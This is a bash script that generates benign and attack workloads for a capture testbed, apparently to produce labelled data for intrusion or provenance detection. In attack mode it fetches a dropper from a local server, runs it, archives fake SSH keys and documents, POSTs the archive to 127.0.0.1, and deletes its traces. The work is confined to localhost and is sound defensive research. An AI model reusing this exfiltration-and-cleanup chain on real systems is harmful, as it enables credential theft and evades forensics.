#!/usr/bin/env bash
# Real workload for the capture testbed. Everything happens inside $W (a
# fresh temp dir) and on 127.0.0.1; nothing leaves the machine.
#
#   run_scenario.sh MODE SEED W PORT
#     MODE = benign | attack
#
# Benign tasks (order shuffled by SEED): git commit, python data job, C build,
# archive/restore, search, local web fetch, config edit.
# Attack chain (inserted at a random position): drive-by download of a
# dropper, execution, credential + document collection, staging archive,
# exfiltration over HTTP POST, anti-forensic deletion of dropper and stage.
set -u
MODE=$1; SEED=$2; W=$3; PORT=$4
RANDOM=$SEED
mkdir -p "$W"/{home/docs,home/.ssh,repo,build,srv,dl,tmp,out}
for i in $(seq 1 $((4 + RANDOM % 5))); do
  head -c $((2000 + RANDOM % 6000)) /dev/urandom | base64 > "$W/home/docs/report_$i.txt"
done
echo "-----BEGIN FAKE KEY----- $(head -c 64 /dev/urandom | base64) -----END FAKE KEY-----" > "$W/home/.ssh/id_fake"
printf 'name,value\n' > "$W/home/docs/data.csv"
for i in $(seq 1 200); do printf 'k%d,%d\n' $i $((RANDOM % 1000)) >> "$W/home/docs/data.csv"; done
cat > "$W/srv/payload.sh" <<EOF
#!/bin/sh
cat "$W/home/.ssh/id_fake" > /dev/null
tar czf "$W/tmp/.stage.tgz" -C "$W/home" docs .ssh 2>/dev/null
curl -s -X POST --data-binary @"$W/tmp/.stage.tgz" "http://127.0.0.1:$PORT/upload" > /dev/null
rm -f "$W/tmp/.stage.tgz" "\$0"
EOF
echo '<html>status ok</html>' > "$W/srv/index.html"

(cd "$W/srv" && exec python3 -m http.server "$PORT" --bind 127.0.0.1 > /dev/null 2>&1) &
SRV=$!
sleep 0.6
cd "$W"

t_git()    { cd "$W/repo"; git init -q . ; cp "$W"/home/docs/report_1.txt .; git add -A;
             git -c user.name=t -c user.email=t@example.invalid commit -q -m init; cd "$W"; }
t_python() { python3 -c "
import csv,statistics
rows=list(csv.DictReader(open('$W/home/docs/data.csv')))
v=[int(r['value']) for r in rows]
open('$W/out/stats.txt','w').write(f'{statistics.mean(v)} {statistics.pstdev(v)}')"; }
t_build()  { printf '#include <stdio.h>\nint main(){puts("hi");return 0;}\n' > "$W/build/m.c";
             gcc -O0 -o "$W/build/m" "$W/build/m.c" && "$W/build/m" > /dev/null; }
t_archive(){ tar czf "$W/out/backup.tgz" -C "$W/home" docs; mkdir -p "$W/out/restore";
             tar xzf "$W/out/backup.tgz" -C "$W/out/restore"; }
t_search() { find "$W/home" -name '*.txt' | xargs grep -c 'A' > "$W/out/hits.txt" 2>/dev/null; }
t_web()    { curl -s "http://127.0.0.1:$PORT/index.html" -o "$W/out/index.html"; }
t_edit()   { printf 'mode=1\n' > "$W/out/app.conf"; sed -i 's/mode=1/mode=2/' "$W/out/app.conf";
             cp "$W/out/app.conf" "$W/out/app.conf.bak"; rm -f "$W/out/app.conf.bak"; }
t_attack() { curl -s "http://127.0.0.1:$PORT/payload.sh" -o "$W/dl/payload.sh";
             chmod +x "$W/dl/payload.sh"; "$W/dl/payload.sh"; }

TASKS=(t_git t_python t_build t_archive t_search t_web t_edit)
# shuffle + repeat some tasks to vary graph shape
SEQ=()
for r in 1 2; do
  for t in "${TASKS[@]}"; do (( RANDOM % 3 )) && SEQ+=("$t"); done
done
if [ "$MODE" = attack ]; then
  pos=$(( RANDOM % (${#SEQ[@]} + 1) ))
  SEQ=("${SEQ[@]:0:$pos}" t_attack "${SEQ[@]:$pos}")
fi
for t in "${SEQ[@]}"; do $t; done
kill $SRV 2>/dev/null; wait $SRV 2>/dev/null
exit 0
